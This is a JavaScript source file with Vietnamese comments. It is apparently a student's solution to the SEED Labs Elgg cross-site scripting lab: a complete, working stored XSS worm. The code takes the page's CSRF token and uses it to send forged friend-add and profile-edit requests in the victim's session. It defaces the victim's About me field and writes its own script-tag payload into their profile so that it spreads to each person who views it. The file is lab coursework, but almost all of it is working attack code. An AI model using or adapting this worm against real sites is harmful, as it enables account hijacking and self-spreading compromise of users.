/*
 * ============================================================================
 *  x.js — WORM XSS THẬT CHO LAB CỤC BỘ (Elgg For SEED Labs)
 * ============================================================================
 *
 *  ⚠️ CHỈ DÙNG TRONG MÔI TRƯỜNG LAB CÔ LẬP (localhost / VM) VỚI TÀI KHOẢN GIẢ.
 *     File này thực hiện các request thay đổi trạng thái trong phiên của người
 *     đang xem trang (nạn nhân) — đúng như một Stored XSS worm. Không dùng cho
 *     hệ thống thật.
 *
 *  Được tải về qua payload trong trường Brief description:
 *      <script src=http://127.0.0.1:8000/x.js></script>
 *
 *  Khi chạy, worm thực hiện 3 hành vi theo đề bài:
 *    1) Tự động kết bạn với tài khoản tấn công (samy, guid 41).
 *    2) Đổi About me thành "Tài khoản này đã bị Hack bởi <MSV>".
 *    3) Ghi lại chính payload vào Brief description của nạn nhân
 *       → tự lan truyền khi người khác xem hồ sơ.
 *
 *  Cơ chế "vượt CSRF": worm đọc token từ biến JS `elgg.security.token` mà
 *  chính ứng dụng nhúng vào trang — đây là lý do XSS nguy hiểm hơn CSRF thường.
 * ============================================================================
 */
(function () {
  "use strict";

  var ATTACKER_GUID = 41; // guid của tài khoản tấn công "samy"
  var MSV = "23001927"; // mã sinh viên ghi vào About me
  var REDIRECT_TO_OWN_PROFILE = true;
  var REDIRECT_DELAY_MS = 1600;

  // Chống chạy lặp trong cùng một lần tải trang (mỗi lần tải trang mới vẫn chạy).
  if (window.__seedXssWormRan) return;
  window.__seedXssWormRan = true;

  var e = window.elgg;
  if (!e || !e.session || !e.session.user || !e.security || !e.security.token) {
    return;
  }

  var me = e.session.user;
  if (!me.username) return;

  // Không tấn công chính tài khoản của kẻ tấn công (chống lặp vô ích).
  if (me.guid === ATTACKER_GUID || me.username === "samy") return;

  var token = e.security.token.__elgg_token;
  var ts = e.security.token.__elgg_ts;
  if (!token) return;

  // Lấy đúng URL của chính file worm đang chạy để tự nhân bản.
  // Nhờ đó payload ghi lại trùng khớp với payload ban đầu (cùng host/cổng).
  var current = document.currentScript;
  var src = (current && current.src) || "http://127.0.0.1:8000/x.js";
  var payload = "<script src=" + src + "></scr" + "ipt>";
  var about = "Tài khoản này đã bị Hack bởi " + MSV;

  function post(url, data) {
    var body = new URLSearchParams();
    Object.keys(data).forEach(function (key) {
      body.append(key, data[key]);
    });
    return fetch(url, {
      method: "POST",
      credentials: "same-origin", // trình duyệt vẫn tự gửi cookie phiên (HttpOnly)
      headers: { "Content-Type": "application/x-www-form-urlencoded" },
      body: body.toString(),
    });
  }

  // (1) Kết bạn với attacker.
  post("/action/friends/add", {
    friend: String(ATTACKER_GUID),
    __elgg_token: token,
    __elgg_ts: String(ts),
  }).catch(function () {});

  // (2)+(3) Đổi About me và ghi lại payload vào Brief description.
  post("/action/profile/edit", {
    briefdescription: payload,
    description: about,
    "accesslevel[briefdescription]": "2",
    "accesslevel[description]": "2",
    __elgg_token: token,
    __elgg_ts: String(ts),
  }).catch(function () {});

  // Tùy chọn cho buổi quay video: đưa nạn nhân về hồ sơ của chính họ để
  // thấy ngay nội dung bị thay đổi. Có thể tắt bằng REDIRECT_TO_OWN_PROFILE.
  if (REDIRECT_TO_OWN_PROFILE && typeof setTimeout === "function") {
    try {
      var own = "/profile/" + me.username;
      if (window.location && window.location.pathname !== own) {
        setTimeout(function () {
          window.location.href = own;
        }, REDIRECT_DELAY_MS);
      }
    } catch (err) {
      /* bỏ qua */
    }
  }
})();
